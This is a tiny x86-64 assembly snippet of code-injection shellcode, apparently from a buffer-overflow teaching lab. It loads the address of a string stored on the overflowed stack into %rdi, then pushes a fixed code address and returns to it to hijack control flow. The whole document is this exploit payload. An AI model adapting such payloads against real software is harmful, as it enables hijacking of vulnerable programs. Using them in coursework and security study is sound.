# String at buffer + 64 = 0x55652788 + 64 = 0x556527c8
movq $0x556527c8, %rdi
movq $0x555555555c71, %rax
pushq %rax
ret
